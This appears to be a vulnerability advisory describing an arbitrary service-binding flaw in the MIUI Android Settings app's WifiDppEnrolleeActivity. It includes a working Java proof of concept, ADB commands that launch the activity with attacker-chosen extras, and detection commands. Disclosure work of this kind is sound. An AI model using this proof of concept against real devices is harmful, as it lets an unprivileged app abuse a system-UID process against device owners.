# MD03: Settings -- Arbitrary Service Binding (System UID) `[MEDIUM]`

| Property   | Value                                                        |
|------------|--------------------------------------------------------------|
| Severity   | MEDIUM                                                       |
| CWE        | CWE-470 (Use of Externally-Controlled Input to Select Classes or Code) |
| Package    | com.android.settings (system app)                            |
| Component  | com.android.settings.wifi.dpp.WifiDppEnrolleeActivity        |
| Verified   | 2026-07-21 (Redmi Note 11, spesn, Android 11 / SDK 30)       |

## Description

`WifiDppEnrolleeActivity` accepts two intent extras -- `floating_service_pkg` and
`floating_service_path` -- that control which service component the Settings app binds
to. Because `com.android.settings` runs as a system UID, the service binding occurs
in a privileged context.

The activity does not validate the service component against a whitelist. A malicious
app can supply an arbitrary package and service class name, causing the Settings app
to bind to a service in the attacker's app. The attacker's service then receives calls
with the Settings app's system-level permissions.

No permissions are required to launch `WifiDppEnrolleeActivity` with these extras.

## Impact

An unprivileged application can coerce the Settings system app (system UID) into binding
to a service controlled by the attacker. This causes callbacks from a privileged process
to execute code in the attacker's context, enabling privilege confusion. Potential outcomes
include bypassing permission checks, accessing Settings-internal data, or escalating via
further chaining with the bound service interface.

## PoC (Java)

```java
// AndroidManifest.xml (relevant portion)
// <service android:name=".FakeWifiDppService"
//          android:exported="false">
// </service>

public class FakeWifiDppService extends Service {
    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        Log.d("POC", "Settings (system UID) bound to attacker service!");
        Log.d("POC", "Calling UID: " + Binder.getCallingUid());

        return new IFakeBinder.Stub() {
            // Implement the expected AIDL stub methods here
            // Settings app will call these with system privileges
        };
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d("POC", "Service started by Settings app");
        return START_NOT_STICKY;
    }
}

// Trigger code in MainActivity or BroadcastReceiver
public class SettingsBindPoc {
    public static void trigger(Context context) {
        Intent intent = new Intent();
        intent.setComponent(new ComponentName(
            "com.android.settings",
            "com.android.settings.wifi.dpp.WifiDppEnrolleeActivity"
        ));
        intent.putExtra("floating_service_pkg", "com.attacker.poc");
        intent.putExtra("floating_service_path",
            "com.attacker.poc.FakeWifiDppService");
        intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        context.startActivity(intent);
    }
}
```

## PoC (ADB)

```bash
# Install the malicious APK with the fake service
adb install settings_bind.apk

# Launch the vulnerable activity via ADB, pointing to attacker's service
adb shell am start -n com.android.settings/com.android.settings.wifi.dpp.WifiDppEnrolleeActivity \
    --es floating_service_pkg com.attacker.poc \
    --es floating_service_path com.attacker.poc.FakeWifiDppService

# Verify the binding occurred
adb logcat -s POC:D | grep "system UID"
adb shell dumpsys activity services com.attacker.poc

# Confirm Settings process bound to attacker's service
adb shell ps -A | grep settings
adb shell cat /proc/$(adb shell pidof com.android.settings)/status | grep Uid
```

## Detection

```bash
# Check if WifiDppEnrolleeActivity is exported (no permission required)
adb shell dumpsys package com.android.settings | grep -A20 "WifiDppEnrolleeActivity"

# Monitor for unexpected service bindings from Settings
adb logcat | grep -E "WifiDpp|floating_service|ServiceManager.*bind"

# Identify all bound services across the system
adb shell dumpsys activity services | grep -A5 "com.android.settings"

# Check for the floating service extras in launched intents
adb logcat | grep "floating_service"
```

## Affected Versions

| Version                | Affected |
|------------------------|----------|
| com.android.settings (MIUI 13) | Yes |
| MIUI 13.0.7.0          | Yes      |
| MIUI 14 (unverified)   | Unknown  |

## Reference

- CWE-470: https://cwe.mitre.org/data/definitions/470.html
